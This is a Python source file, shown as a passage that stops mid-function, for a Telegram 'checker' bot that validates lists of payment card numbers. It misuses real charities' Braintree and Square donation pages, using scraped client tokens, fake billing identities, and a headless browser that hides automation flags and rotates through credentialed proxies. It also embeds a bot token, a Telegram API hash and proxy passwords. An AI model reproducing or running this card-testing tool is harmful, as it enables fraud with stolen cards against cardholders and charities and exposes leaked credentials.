#!/usr/bin/env python3
# ============================================================
#  main.py — GiveWP Square v7.4 + Braintree 3DS (aiogram 3)
#  v8 — Square v7.4 + Braintree single-only + colored buttons
#       + custom emoji (raw Bot API for style/icon_custom_emoji_id)
# ============================================================

import os
import re
import sys
import json
import time
import base64
import random
import string
import asyncio
import httpx
from datetime import datetime

from aiogram import Bot, Dispatcher, F
from aiogram.client.default import DefaultBotProperties
from aiogram.types import (
    Message, CallbackQuery, BufferedInputFile,
    InlineKeyboardMarkup, InlineKeyboardButton,
)
from aiogram.filters import Command
from faker import Faker

from telethon import TelegramClient, types as tl_types
from telethon.sessions import StringSession
from telethon.errors import (
    InviteRequestSentError, ChannelPrivateError, FloodWaitError,
    UsernameNotOccupiedError, UsernameInvalidError,
)
from telethon.tl.functions.channels import JoinChannelRequest
from telethon.tl.functions.messages import ImportChatInviteRequest, CheckChatInviteRequest

try:
    from playwright.async_api import async_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    async_playwright = None
    HAS_PLAYWRIGHT = False

fake = Faker()

# ═══════════════════ Telethon ═══════════════════
TG_API_ID = 38931013
TG_API_HASH = "706997d42dd0e79e3d12debc1816001b"
TG_SESSION_FILE = "session.txt"

# ==================== Braintree Config ====================
SITE_URL = "https://cllsupport.org.uk"
DONATE_URL = f"{SITE_URL}/donate/"
BRAINTREE_GRAPHQL = "https://payments.braintree-api.com/graphql"
BRAINTREE_API = "https://api.braintreegateway.com"

STATUS_MAP = {
    "authenticate_successful": "PASSED",
    "authenticate_attempt_successful": "PASSED",
    "challenge_required": "OTP_REQUIRED",
    "authenticate_frictionless_failed": "OTP_REQUIRED",
    "lookup_card_error": "NOT_ENROLLED",
    "authenticate_rejected": "NOT_ENROLLED",
    "lookup_error": "ERROR",
    "authenticate_unavailable": "NOT_ENROLLED",
    "authenticate_error": "ERROR",
    "no_response": "FAILED",
}
STATUS_EMOJI = {"PASSED": "✅", "OTP_REQUIRED": "🔐", "NOT_ENROLLED": "⚠️",
                "DECLINED": "🚫", "FAILED": "❌", "ERROR": "❌"}

# ==================== Square Config ====================
SQUARE_DEFAULT_URL = "https://www.andrewscenter.com/donate/"
SQUARE_URL_FILE = "square_url.txt"
SQUARE_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
             "(KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36")

# ==================== Settings ====================
TOKEN = '8840828420:AAEzYToODDQIt-gSl89FmaDNhytOH9t4W6M'
ADMINS = [6843321125]
VIP_USERS = {}
ALL_USERS = set()
stop_users = {}
last_check_time = {}
ANTI_SPAM_SECONDS = 7
CODES = {}
pending_files = {}
hit_counter = 0
HIT_CHAT_ID = -1002429830194
VIP_FILE_LIMIT = 2000
SPLIT_MIN_PER_PART = 300

SCR_LIMITS = {"free": 10000, "vip": 50000, "admin": 100000}
BIN_CACHE = {}

SQUARE_PROXIES = [
    "181.177.75.83:8800:213287:jP3gx6hBPhN",
    "175.29.135.7:5433:5K05CT880J2D:VE1MSDRGFDZB",
    "uk-free-proxy.g-w.info:59782:meetthejack:8ohlsid7hlPenEdsAbQ",
    "175.29.133.8:5433:799JRELTBPAE:F7BQ7D3EQSQA",
    "181.177.72.155:8800:213287:jP3gx6hBPhN",
    "181.177.72.113:8800:213287:jP3gx6hBPhN",
    "154.9.131.106:45378:matwilland:T68DKKgz7c",
    "23.188.208.26:58049:MamunBoss:Update_Verizon",
    "179.61.252.128:21300:bryanmopo45082:LybCY3F32",
    "181.177.75.131:8800:213287:jP3gx6hBPhN",
    "9.236.133.23:45765:valorbotP818i:iTR3ZMI5Efw6",
]
_sq_proxy_cycle = 0
_sq_dead_proxies = set()
RETRY_ON_PROXY_FAIL = 3

bot = Bot(token=TOKEN, default=DefaultBotProperties(parse_mode="HTML"))
dp = Dispatcher()

# ══════════════════════════════════════════════════════════════
#  Custom emoji IDs
# ══════════════════════════════════════════════════════════════
BUTTON_EMOJI = {
    "my_account": "5769407874836995779",
    "tools": "5766923897681225955",
    "charge": "6042051651462766312",
    "plans": "6039601162167000043",
    "auth": "6039764379514183646",
    "stop": "5447644880824181073",
    "ban": "5240241223632954241",
    "addpm": "6039789659691688114",
    "rmpm": "6039509292816539971",
}

EXTRA_EMOJI = {
    "✏️": "6039799336253005542",
    "⛏️": "5769425144900492813",
    "🐞": "5767158918291661192",
    "🆘": "5769149893331394159",
    "🪙": "6039464101170650172",
    "🦇": "6037581290587298971",
    "🖥️": "5769333915500158495",
    "❗️": "6039761428871650505",
    "💬": "6035382241561944529",
    "🔄": "6041799438098242675",
    "⬆️": "6050777375740796362",
    "✨": "6035186575736840970",
}

PREMIUM_EMOJI_IDS = {
    "⚡": "6037229996622225123", "📌": "6037597564218384009", "🤖": "6039619012051082706",
    "🔥": "5206607081334906820", "💳": "5445353829304387411", "💵": "5197434882321567830",
    "❌": "6039615816595414817", "⏱": "5382194935057372936", "🏦": "5332455502917949981",
    "🌐": "5447410659077661506", "👤": "6041709716231429926", "🛡": "5197288647275071607",
    "👑": "5256143829672672750", "🔗": "5933844889652432294", "📊": "5231200819986047254",
    "🚀": "5195033767969839232", "💎": "5352836170709474118", "✅": "6034891730526935918",
    "👥": "6046639187636003094", "🦾": "6042051651462766312", "🌟": "5956369596528204273",
    "💰": "6125337376639161874", "🎉": "6039789659691688114", "🔈": "5388632425314140043",
    "😂": "5352615886131831104", "⭐": "6034999602925542852", "🎺": "5929509352095354418",
    "👁": "5976794472418121581", "💀": "5976323628038363401", "🛑": "5260293700088511294",
    "🧹": "5260293700088511294", "📁": "5260293700088511294", "🔧": "6026056450223116307",
    "📤": "6026056450223116307", "📥": "6026056450223116307", "😱": "5222466772061436244",
    "🎁": "6026316531967726726", "⏸": "6026056450223116307", "💸": "5231449120635370684",
    "🛍": "5229064374403998351", "🔜": "5440621591387980068", "⏹": "5359543311897998264",
    "ADMIN": "6125216237086579378", "GATE": "5929335569128623821", "BOT": "6039619012051082706",
    "VIP": "6039601162167000043", "TOOLS": "6026056450223116307",
    "⛔": "6041670868252237690", "⏺": "6026056450223116307", "😬": "6125216237086579378",
    "💸️": "6122682287986317242", "📋": "5978964719392787593",
    "🧪": "5967643103996158855", "⚠️": "5420323339723881652"
}
PREMIUM_EMOJI_IDS.update(EXTRA_EMOJI)


def premium_emoji(text):
    if not text:
        return text
    parts = re.split(r'(<code>.*?</code>)', text, flags=re.DOTALL)
    out = []
    for p in parts:
        if p.startswith('<code>'):
            out.append(p)
        else:
            for emoji in sorted(PREMIUM_EMOJI_IDS.keys(), key=len, reverse=True):
                if emoji in p:
                    p = p.replace(emoji, f'<tg-emoji emoji-id="{PREMIUM_EMOJI_IDS[emoji]}">{emoji}</tg-emoji>')
            out.append(p)
    return ''.join(out)


def get_user_status(user_id):
    if user_id in ADMINS: return "Admin 👑"
    if user_id in VIP_USERS and VIP_USERS[user_id] > time.time(): return "Premium 💎"
    return "Free User 🤖"


def get_scr_limit(user_id):
    if user_id in ADMINS: return SCR_LIMITS["admin"]
    if user_id in VIP_USERS and VIP_USERS[user_id] > time.time(): return SCR_LIMITS["vip"]
    return SCR_LIMITS["free"]


# ==================== Raw Bot API keyboard (supports style + icon) ====================
def _kb_raw(rows):
    """Build raw inline_keyboard JSON with style + icon_custom_emoji_id."""
    keyboard = []
    for row in rows:
        r = []
        for b in row:
            r.append(dict(b))
        keyboard.append(r)
    return {"inline_keyboard": keyboard}


async def _api_call(method, payload):
    """Direct Bot API call — needed because aiogram 3 rejects style/icon_custom_emoji_id."""
    url = f"https://api.telegram.org/bot{TOKEN}/{method}"
    try:
        async with httpx.AsyncClient(timeout=30) as c:
            r = await c.post(url, json=payload)
            return r.json()
    except Exception as e:
        return {"ok": False, "description": str(e)}


async def send_raw(chat_id, text, rows=None, reply_to=None):
    payload = {"chat_id": chat_id, "text": text, "parse_mode": "HTML"}
    if rows is not None:
        payload["reply_markup"] = _kb_raw(rows)
    if reply_to:
        payload["reply_to_message_id"] = reply_to
        payload["allow_sending_without_reply"] = True
    return await _api_call("sendMessage", payload)


async def edit_raw(chat_id, message_id, text, rows=None):
    payload = {"chat_id": chat_id, "message_id": message_id, "text": text, "parse_mode": "HTML"}
    if rows is not None:
        payload["reply_markup"] = _kb_raw(rows)
    return await _api_call("editMessageText", payload)


async def reply_raw(message: Message, text, rows=None):
    return await send_raw(message.chat.id, text, rows=rows, reply_to=message.message_id)


async def answer_raw(call: CallbackQuery, text=None, show_alert=False):
    payload = {"callback_query_id": call.id}
    if text is not None:
        payload["text"] = text
        payload["show_alert"] = show_alert
    await _api_call("answerCallbackQuery", payload)


async def safe_edit(call: CallbackQuery, text, rows=None):
    try:
        await edit_raw(call.message.chat.id, call.message.message_id, text, rows)
    except Exception:
        pass


# ==================== Telethon ====================
tg_client = None
tg_lock = asyncio.Lock()


def _load_session():
    if os.path.exists(TG_SESSION_FILE):
        try:
            with open(TG_SESSION_FILE, "r") as f:
                return f.read().strip()
        except Exception:
            return None
    return None


async def init_telethon():
    global tg_client
    if not TG_API_ID or not TG_API_HASH: return False
    s = _load_session()
    if not s: return False
    try:
        try: StringSession(s)
        except Exception: return False
        tg_client = TelegramClient(StringSession(s), TG_API_ID, TG_API_HASH)
        await tg_client.connect()
        if not await tg_client.is_user_authorized():
            await tg_client.disconnect()
            tg_client = None
            return False
        return True
    except Exception:
        tg_client = None
        return False


async def reload_telethon(new_session):
    global tg_client
    async with tg_lock:
        if tg_client:
            try: await tg_client.disconnect()
            except Exception: pass
            tg_client = None
        with open(TG_SESSION_FILE, "w") as f:
            f.write(new_session)
        return await init_telethon()


# ==================== Card Regex ====================
CARD_REGEX = re.compile(
    r'(?<!\d)(\d{12,19})\s*[|:/\s]\s*(\d{1,2})\s*[|:/\s]\s*(\d{2,4})\s*[|:/\s]\s*(\d{3,4})(?!\d)'
)


def normalize_card(card):
    parts = card.split("|")
    if len(parts) < 4: return None
    try:
        num, mm, yy, cvv = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
        if len(num) < 12 or len(num) > 19 or not num.isdigit(): return None
        m = int(mm)
        if m < 1 or m > 12: return None
        if len(yy) == 2: yy = "20" + yy
        if len(yy) != 4: return None
        y = int(yy)
        if y < 2000 or y > 2099: return None
        if len(cvv) < 3 or len(cvv) > 4 or not cvv.isdigit(): return None
        return f"{num}|{m:02d}|{yy}|{cvv}"
    except Exception:
        return None


def is_expired(card):
    try:
        p = card.split("|")
        m = int(p[1]); y = int(p[2])
        now = datetime.now()
        return y < now.year or (y == now.year and m < now.month)
    except Exception:
        return True


def extract_cards_from_text(text):
    out = []
    for m in CARD_REGEX.finditer(text):
        n, mm, yy, cvv = m.groups()
        c = normalize_card(f"{n}|{mm}|{yy}|{cvv}")
        if c: out.append(c)
    return out


# ==================== BIN ====================
async def get_bin_info(bin_number):
    if bin_number in BIN_CACHE: return BIN_CACHE[bin_number]
    for url in [f"https://bins.antipublic.cc/bins/{bin_number}", f"https://lookup.binlist.net/{bin_number}"]:
        try:
            async with httpx.AsyncClient(timeout=10) as client:
                r = await client.get(url)
            if r.status_code != 200: continue
            data = r.json()
            brand = data.get("scheme") or data.get("brand") or data.get("type")
            card_type = data.get("type") or data.get("card_type")
            bank = data.get("bank", {}).get("name") if isinstance(data.get("bank"), dict) else data.get("bank")
            country = data.get("country", {}).get("name") if isinstance(data.get("country"), dict) else data.get("country")
            if not bank: bank = data.get("issuer") or data.get("bank_name")
            if not country: country = data.get("country_name")
            if brand or bank or country:
                result = (f"{brand or 'Unknown'} - {card_type or 'Unknown'}", bank or "Unknown", country or "Unknown")
                BIN_CACHE[bin_number] = result
                return result
        except Exception:
            continue
        await asyncio.sleep(0.3)
    return "Unknown", "Unknown", "Unknown"


async def get_country_code(bin_number):
    if bin_number in BIN_CACHE:
        return BIN_CACHE[bin_number][2]
    for url in [f"https://bins.antipublic.cc/bins/{bin_number}", f"https://lookup.binlist.net/{bin_number}"]:
        try:
            async with httpx.AsyncClient(timeout=10) as client:
                r = await client.get(url)
            if r.status_code != 200: continue
            data = r.json()
            country = data.get("country", {}).get("name") if isinstance(data.get("country"), dict) else data.get("country")
            if not country: country = data.get("country_name")
            if country: return country
        except Exception:
            continue
        await asyncio.sleep(0.3)
    return "Unknown"


# ==================== Ban ====================
BLOCK_FILE = "blockusers.txt"
def load_blocked():
    if not os.path.exists(BLOCK_FILE):
        open(BLOCK_FILE, "w").close(); return set()
    with open(BLOCK_FILE, "r") as f:
        return set(l.strip() for l in f if l.strip())
def save_blocked(s):
    with open(BLOCK_FILE, "w") as f:
        for uid in s: f.write(f"{uid}\n")
def is_banned(uid): return str(uid) in load_blocked()
def add_ban(uid):
    s = load_blocked(); s.add(str(uid)); save_blocked(s)
def remove_ban(uid):
    s = load_blocked(); s.discard(str(uid)); save_blocked(s)

BAN_REPLY_TEXT = premium_emoji("⛔ You have been banned. Please contact the admin to get unbanned.")

def banned_guard(message):
    if is_banned(message.from_user.id):
        try:
            asyncio.create_task(reply_raw(message, BAN_REPLY_TEXT))
        except Exception:
            pass
        return True
    return False


# ==================== Braintree (single only) ====================
def bt_lookup_bin(bin_num):
    try:
        r = httpx.get(
            f"https://lookup.binlist.net/{bin_num}",
            headers={'Accept-Version': '3', 'User-Agent': 'Mozilla/5.0'},
            timeout=5
        )
        data = r.json()
        scheme = data.get('scheme', 'UNKNOWN').upper()
        card_type = data.get('type', 'UNKNOWN').upper()
        bank = data.get('bank', {}).get('name', 'GENERIC').upper()
        country_code = data.get('country', {}).get('alpha2', 'XX').upper()
        prepaid = data.get('prepaid', False)
        return f"{scheme} {card_type} - {bank} ({country_code})" + (" | PREPAID" if prepaid else "")
    except Exception:
        return "UNKNOWN BIN"


def bt_detect_brand(cc):
    if cc.startswith("4"): return "VISA"
    if cc.startswith("5"): return "MASTERCARD"
    if cc.startswith("3"): return "AMEX"
    return "DISCOVER"


class BraintreeChecker:
    def __init__(self):
        self.session = httpx.Client(timeout=30, headers={
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/148.0.0.0 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml",
            "Accept-Language": "en-GB,en;q=0.9",
        })
        self.auth = None
        self.merch = None
        self.last_refresh = 0

    def refresh(self, force=False):
        now = time.time()
        if not force and self.auth and self.merch and (now - self.last_refresh) < 300:
            return True
        try:
            r = self.session.get(DONATE_URL, timeout=20)
            m = re.search(r'name="clientToken"\s+value="([^"]+)"', r.text)
            if not m:
                m = re.search(r'var\s+wc_braintree_client_token\s*=\s*\["(.*?)"\]', r.text)
            if m:
                token_b64 = m.group(1)
                decoded = base64.b64decode(token_b64).decode("utf-8")
                data = json.loads(decoded)
                auth = data.get("authorizationFingerprint", "")
                merch = data.get("merchantId", "")
                if auth and merch:
                    self.auth = auth
                    self.merch = merch
                    self.last_refresh = now
                    return True
        except Exception:
            pass
        return False

    def tokenize_card(self, cc, mm, yy, cvv):
        if len(yy) == 2: yy = "20" + yy
        query = """mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
            tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 } }
        }"""
        variables = {"input": {"creditCard": {"number": cc, "expirationMonth": mm,
                     "expirationYear": yy, "cvv": cvv}, "options": {"validate": False}}}
        headers = {"User-Agent": fake.user_agent(), "Accept": "application/json",
                   "Authorization": f"Bearer {self.auth}", "Braintree-Version": "2018-05-10",
                   "Content-Type": "application/json"}
        body = {"clientSdkMetadata": {"source": "client", "integration": "custom",
                "sessionId": str(fake.uuid4())}, "query": query, "variables": variables,
                "operationName": "TokenizeCreditCard"}
        try:
            resp = self.session.post(BRAINTREE_GRAPHQL, headers=headers, json=body, timeout=30)
            data = resp.json()
            if "errors" in data:
                return None, None, None, data["errors"][0].get("message", "Unknown")
            token = data["data"]["tokenizeCreditCard"]["token"]
            ci = data["data"]["tokenizeCreditCard"]["creditCard"]
            return token, ci.get("last4", ""), ci.get("brandCode", "VISA"), None
        except Exception as e:
            return None, None, None, str(e)[:80]

    def lookup_3ds(self, token, cc):
        url = f"{BRAINTREE_API}/merchants/{self.merch}/client_api/v1/payment_methods/{token}/three_d_secure/lookup"
        payload = {
            "amount": "1.00", "browserColorDepth": 24, "browserJavaEnabled": False,
            "browserJavascriptEnabled": True, "browserLanguage": "en-GB",
            "browserScreenHeight": 800, "browserScreenWidth": 360,
            "browserTimeZone": -345, "deviceChannel": "Browser",
            "additionalInfo": {"ipAddress": fake.ipv4(), "billingLine1": "New York",
                "billingCity": "New York", "billingState": "NY", "billingPostalCode": "10080",
                "billingCountryCode": "US", "billingPhoneNumber": "998773772",
                "billingGivenName": "John", "billingSurname": "Doe",
                "email": f"john{random.randint(100, 999)}@gmail.com"},
            "bin": cc[:6], "dfReferenceId": f"0_{fake.uuid4()}",
            "clientMetadata": {"requestedThreeDSecureVersion": "2", "sdkVersion": "web/3.115.1",
                "cardinalDeviceDataCollectionTimeElapsed": random.randint(400, 2000),
                "issuerDeviceDataCollectionTimeElapsed": random.randint(800, 5000),
                "issuerDeviceDataCollectionResult": True},
            "authorizationFingerprint": self.auth,
            "braintreeLibraryVersion": "braintree/web/3.115.1",
            "_meta": {"merchantAppId": "cllsupport.org.uk", "platform": "web",
                "sdkVersion": "3.115.1", "source": "client", "integration": "custom",
                "integrationType": "custom", "sessionId": str(fake.uuid4())},
        }
        try:
            resp = self.session.post(url, headers={"User-Agent": fake.user_agent(),
                "Accept": "application/json", "Content-Type": "application/json"},
                json=payload, timeout=45)
            if resp.status_code in [200, 201] and resp.text.strip():
                return resp.json()
        except Exception:
            pass
        return {}

    def parse_status(self, lookup):
        try: return lookup["paymentMethod"]["threeDSecureInfo"]["status"]
        except Exception:
            ls = json.dumps(lookup)
            for code in STATUS_MAP:
                if code in ls: return code
        return "no_response"

    def get_enrolled(self, lookup, result_code):
        try:
            e = lookup["paymentMethod"]["threeDSecureInfo"]["enrolled"]
            return {"Y": "ENROLLED", "N": "NOT_ENROLLED", "U": "UNKNOWN"}.get(e, "UNKNOWN")
        except Exception:
            pass
        emap = {"authenticate_successful": "ENROLLED", "authenticate_attempt_successful": "ENROLLED",
                "challenge_required": "ENROLLED", "authenticate_frictionless_failed": "ENROLLED",
                "lookup_card_error": "NOT_ENROLLED", "authenticate_rejected": "NOT_ENROLLED",
                "lookup_error": "NOT_ENROLLED", "authenticate_unavailable": "NOT_ENROLLED",
                "authenticate_error": "NOT_ENROLLED", "no_response": "UNKNOWN"}
        return emap.get(result_code, "UNKNOWN")

    def check_card(self, card_input):
        parts = card_input.strip().replace('/', '|').split('|')
        if len(parts) < 4:
            return {'status': 'ERROR', 'message': 'INVALID_FORMAT', 'brand': 'UNKNOWN',
                    'last4': '0000', 'enrolled': 'N/A', 'time': 0}
        cc, mm, yy, cvv = parts[0].strip(), parts[1].strip().zfill(2), parts[2].strip(), parts[3].strip()
        t0 = time.time()
        if not self.auth or not self.merch: self.refresh(force=True)
        token, last4, brand, err = self.tokenize_card(cc, mm, yy, cvv)
        if not token and self.refresh(force=True):
            token, last4, brand, err = self.tokenize_card(cc, mm, yy, cvv)
        if not token:
            return {'status': 'FAILED', 'message': err or 'TOKEN_FAILED',
                    'brand': bt_detect_brand(cc), 'last4': cc[-4:], 'enrolled': 'N/A',
                    'time': time.time() - t0}
        lookup = self.lookup_3ds(token, cc)
        rc = self.parse_status(lookup)
        return {'status': STATUS_MAP.get(rc, "UNKNOWN"), 'message': rc,
                'brand': brand, 'last4': last4, 'enrolled': self.get_enrolled(lookup, rc),
                'time': time.time() - t0}

bt_checker = BraintreeChecker()


# ==================== Square v7.4 ====================
def _load_square_url():
    if os.path.exists(SQUARE_URL_FILE):
        try:
            with open(SQUARE_URL_FILE) as f:
                u = f.read().strip()
            return u or SQUARE_DEFAULT_URL
        except Exception:
            return SQUARE_DEFAULT_URL
    return SQUARE_DEFAULT_URL


def _save_square_url(url):
    with open(SQUARE_URL_FILE, "w") as f:
        f.write(url)


def _sq_parse_proxy(s):
    p = s.split(":")
    if len(p) == 4:
        return {"host": p[0], "port": p[1], "user": p[2], "pass": p[3]}
    elif len(p) == 2:
        return {"host": p[0], "port": p[1], "user": None, "pass": None}
    return None


def _sq_to_playwright_proxy(p):
    cfg = {"server": f"http://{p['host']}:{p['port']}"}
    if p.get("user"):
        cfg["username"] = p["user"]
        cfg["password"] = p["pass"]
    return cfg


def _sq_get_next_proxy():
    global _sq_proxy_cycle
    if not SQUARE_PROXIES:
        return None, None
    if len(_sq_dead_proxies) >= len(SQUARE_PROXIES):
        _sq_dead_proxies.clear()
    for _ in range(len(SQUARE_PROXIES)):
        proxy_str = SQUARE_PROXIES[_sq_proxy_cycle % len(SQUARE_PROXIES)]
        _sq_proxy_cycle += 1
        if proxy_str in _sq_dead_proxies:
            continue
        p = _sq_parse_proxy(proxy_str)
        if p:
            return proxy_str, p
    _sq_dead_proxies.clear()
    proxy_str = SQUARE_PROXIES[_sq_proxy_cycle % len(SQUARE_PROXIES)]
    _sq_proxy_cycle += 1
    return proxy_str, _sq_parse_proxy(proxy_str)


def _sq_mark_proxy_dead(proxy_str):
    if proxy_str:
        _sq_dead_proxies.add(proxy_str)


class ProxyFail(Exception):
    pass


async def _sq_wait_frame(page, url_part, timeout_s, poll_ms=120):
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        for f in page.frames:
            if url_part in (f.url or ""):
                return f
        await page.wait_for_timeout(poll_ms)
    return None


async def _sq_wait_child_frame(frame, name_part, timeout_s, poll_ms=120):
    deadline = time.time() + timeout_s
    np = name_part.lower()
    while time.time() < deadline:
        for f in frame.child_frames:
            n = ((f.name or "") + " " + (f.url or "")).lower()
            if np in n:
                return f
        await frame.wait_for_timeout(poll_ms)
    return None


async def _sq_fill_fast(frame, selector, value):
    try:
        return await frame.evaluate("""([sel, val]) => {
            const el = document.querySelector(sel);
            if (!el) return false;
            try {
                const desc = Object.getOwnPropertyDescriptor(
                    window.HTMLInputElement.prototype, 'value');
                if (desc && desc.set) desc.set.call(el, val);
                else el.value = val;
                if (el._valueTracker && el._valueTracker.setValue) {
                    el._valueTracker.setValue('');
                } else if (el._valueTracker && el._valueTracker.set) {
                    el._valueTracker.set('');
                }
            } catch(e) { el.value = val; }
            el.dispatchEvent(new Event('input', {bubbles: true}));
            el.dispatchEvent(new Event('change', {bubbles: true}));
            el.dispatchEvent(new Event('blur', {bubbles: true}));
            return true;
        }""", [selector, value])
    except Exception:
        return False


async def _sq_click_with_wait(frame, selectors, timeout_s=5.0, poll_s=0.15):
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        for sel in selectors:
            try:
                loc = frame.locator(sel).first
                if await loc.count() > 0:
                    try:
                        await loc.click(timeout=1500, force=True)
                        return True
                    except Exception:
                        pass
            except Exception:
                continue
        await asyncio.sleep(poll_s)
    return False


async def _sq_wait_donate_button(frame, timeout_s=8.0):
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        for sel in ['button[type="submit"]:has-text("Donate now")',
                    'button:has-text("Donate now")',
                    'button[type="submit"]']:
            try:
                loc = frame.locator(sel).first
                if await loc.count() > 0:
                    try:
                        txt = (await loc.inner_text()).strip().lower()
                    except Exception:
                        txt = ""
                    if 'donate' in txt or 'submit' in txt or not txt:
                        return loc
            except Exception:
                continue
        await asyncio.sleep(0.15)
    return None


SQ_STEP2_COND = """() => {
    const steps = document.querySelectorAll('.givewp-donation-form__step');
    for (const s of steps) {
        if (s.className.includes('--visible') && !s.className.includes('--start')) {
            if (s.querySelector('input[name="firstName"]')) return true;
        }
    }
    return false;
}"""

SQ_STEP3_COND = """() => {
    const steps = document.querySelectorAll('.givewp-donation-form__step');
    for (const s of steps) {
        if (s.className.includes('--visible')) {
            if (s.querySelector('input[name="address1"]')) return true;
        }
    }
    return false;
}"""


async def check_square_fast(card_full, debug=False, target_url=None, proxy_dict=None):
    t_start = time.time()
    result = {"ok": False, "status": "ERROR", "message": "",
              "card": card_full, "elapsed": 0.0}

    if not HAS_PLAYWRIGHT:
        result["message"] = "playwright not installed"
        result["elapsed"] = round(time.time() - t_start, 2)
        return result

    if target_url is None:
        target_url = _load_square_url()

    parts = card_full.replace("/", "|").split("|")
    if len(parts) < 4:
        result["message"] = "invalid card format"
        result["elapsed"] = round(time.time() - t_start, 2)
        return result
    cn, em, ey, cv = (p.strip() for p in parts[:4])
    exp_str = f"{int(em):02d}/{str(ey)[-2:]}"

    first_name, last_name, email = "Brop", "Wafa", "wafabro657@gmail.com"
    address1, address2 = "W23 W 236th Ave", "Kensington Gardens"
    city, state, zip_code = "Schneider", "CA", "90011"
    amount = "1"

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(
            headless=True,
            args=["--no-sandbox", "--disable-setuid-sandbox",
                  "--disable-dev-shm-usage", "--disable-gpu",
                  "--disable-blink-features=AutomationControlled",
                  "--window-size=540,1170"],
        )
        try:
            ctx_kwargs = dict(
                user_agent=SQUARE_UA, viewport={"width": 540, "height": 1170},
                locale="en-US", timezone_id="America/New_York",
                device_scale_factor=2, is_mobile=True, has_touch=True,
                ignore_https_errors=True,
            )
            if proxy_dict:
                ctx_kwargs["proxy"] = proxy_dict
            ctx = await browser.new_context(**ctx_kwargs)
            await ctx.add_init_script("""
                Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
                Object.defineProperty(navigator, 'deviceMemory', {get: () => 8});
            """)
            page = await ctx.new_page()

            captured = {"nonce": None}
            response_data = {"checkout_response": None}
            console_logs = []

            def on_console(msg):
                try:
                    if msg.type in ("error", "warning"):
                        console_logs.append(f"[{msg.type}] {msg.text[:300]}")
                except Exception:
                    pass
            page.on("console", on_console)

            async def on_response(resp):
                try:
                    if "pci-connect.squareup.com" in resp.url and "card-nonce" in resp.url:
                        txt = await resp.text()
                        try:
                            j = json.loads(txt)
                            if j.get("card_nonce"):
                                captured["nonce"] = j["card_nonce"]
                        except Exception:
                            pass
                    if "givewp-route=donate" in resp.url:
                        response_data["checkout_response"] = await resp.text()
                except Exception:
                    pass

            async def intercept_donate(route):
                request = route.request
                if "givewp-route=donate" in request.url and request.method == "POST":
                    pd = request.post_data or ""
                    mod = re.sub(r'(name="donationType"\r\n\r\n)[^\r\n]+', r'\1single', pd)
                    mod = re.sub(r'(name="subscriptionPeriod"\r\n\r\n)[^\r\n]+', r'\1one-time', mod)
                    mod = re.sub(r'(name="subscriptionFrequency"\r\n\r\n)[^\r\n]+', r'\g<1>1', mod)
                    mod = re.sub(r'(name="subscriptionInstallments"\r\n\r\n)[^\r\n]+', r'\g<1>0', mod)
                    await route.continue_(post_data=mod if mod != pd else pd)
                else:
                    await route.continue_()

            page.on("response", on_response)
            await ctx.route("**/*givewp-route=donate*", intercept_donate)

            try:
                await page.goto(target_url, wait_until="domcontentloaded", timeout=45_000)
            except Exception as e:
                es = str(e).lower()
                if any(k in es for k in ("proxy", "timeout", "timed out", "net::err",
                                         "connection", "econnrefused", "err_tunnel")):
                    raise ProxyFail(f"goto: {str(e)[:100]}")
                raise

            give_frame = await _sq_wait_frame(page, "givewp-route=donation-form-view", 8)
            if not give_frame:
                try:
                    await page.reload(wait_until="domcontentloaded", timeout=45_000)
                except Exception as e:
                    raise ProxyFail(f"reload: {str(e)[:100]}")
                give_frame = await _sq_wait_frame(page, "givewp-route=donation-form-view", 10)
            if not give_frame:
                raise ProxyFail("iframe not found after reload")

            for sel in ['button:has-text("One Time")', 'label:has-text("One Time")',
                        'div[role="radio"]:has-text("One Time")', 'span:has-text("One Time")',
                        'li:has-text("One Time")', '[data-value="one-time"]',
                        'input[value="one-time"]']:
                try:
                    loc = give_frame.locator(sel).first
                    if await loc.count() > 0:
                        try:
                            cls = (await loc.get_attribute("class")) or ""
                            aria = (await loc.get_attribute("aria-checked")) or ""
                            if "active" in cls.lower() or aria == "true":
                                break
                        except Exception:
                            pass
                        await loc.click(timeout=1500, force=True)
                        await give_frame.wait_for_timeout(200)
                        break
                except Exception:
                    continue

            for sel in ['input#amount-custom', 'input[placeholder*="amount" i]']:
                if await _sq_fill_fast(give_frame, sel, amount):
                    break

            donate_btn = await _sq_wait_donate_button(give_frame, 8.0)
            donate_clicked = False
            if donate_btn:
                try:
                    await donate_btn.scroll_into_view_if_needed()
                    await donate_btn.click(timeout=3000, force=True)
                    donate_clicked = True
                except Exception:
                    pass
            if not donate_clicked:
                result["message"] = "donate click failed"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            step2_ok = False
            try:
                await give_frame.wait_for_function(SQ_STEP2_COND, timeout=8_000, polling=100)
                step2_ok = True
            except Exception:
                pass
            if not step2_ok:
                result["message"] = "step2 not reached"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            for sel, val in [('input[name="firstName"]', first_name),
                             ('input[name="lastName"]', last_name),
                             ('input[name="email"]', email)]:
                await _sq_fill_fast(give_frame, sel, val)

            cont_clicked = await _sq_click_with_wait(
                give_frame,
                ['button[type="submit"]:has-text("Continue")',
                 'button:has-text("Continue")'],
                timeout_s=5.0,
            )
            if not cont_clicked:
                result["message"] = "continue click failed"
                result["elapsed"] = round(time.time() - t_start, 2)
                return result

            step3_ok = False
            try:
                await give_frame.wait_for_function(SQ_STEP3_COND, timeout=8_000, polling=100)
                step3_ok = True
            except Exception:
                try:
                    for sel, val in [('input[name="firstName"]', first_name),
                                     ('input[name="lastName"]', last_name),
                                     ('input[name="email"]', email)]:
                        await _sq_fill_fast(give_frame, sel, val)
                    await _sq_click_with_wait(
                        give_frame,
                        ['button[type="submit"]:has-text("Continue")',
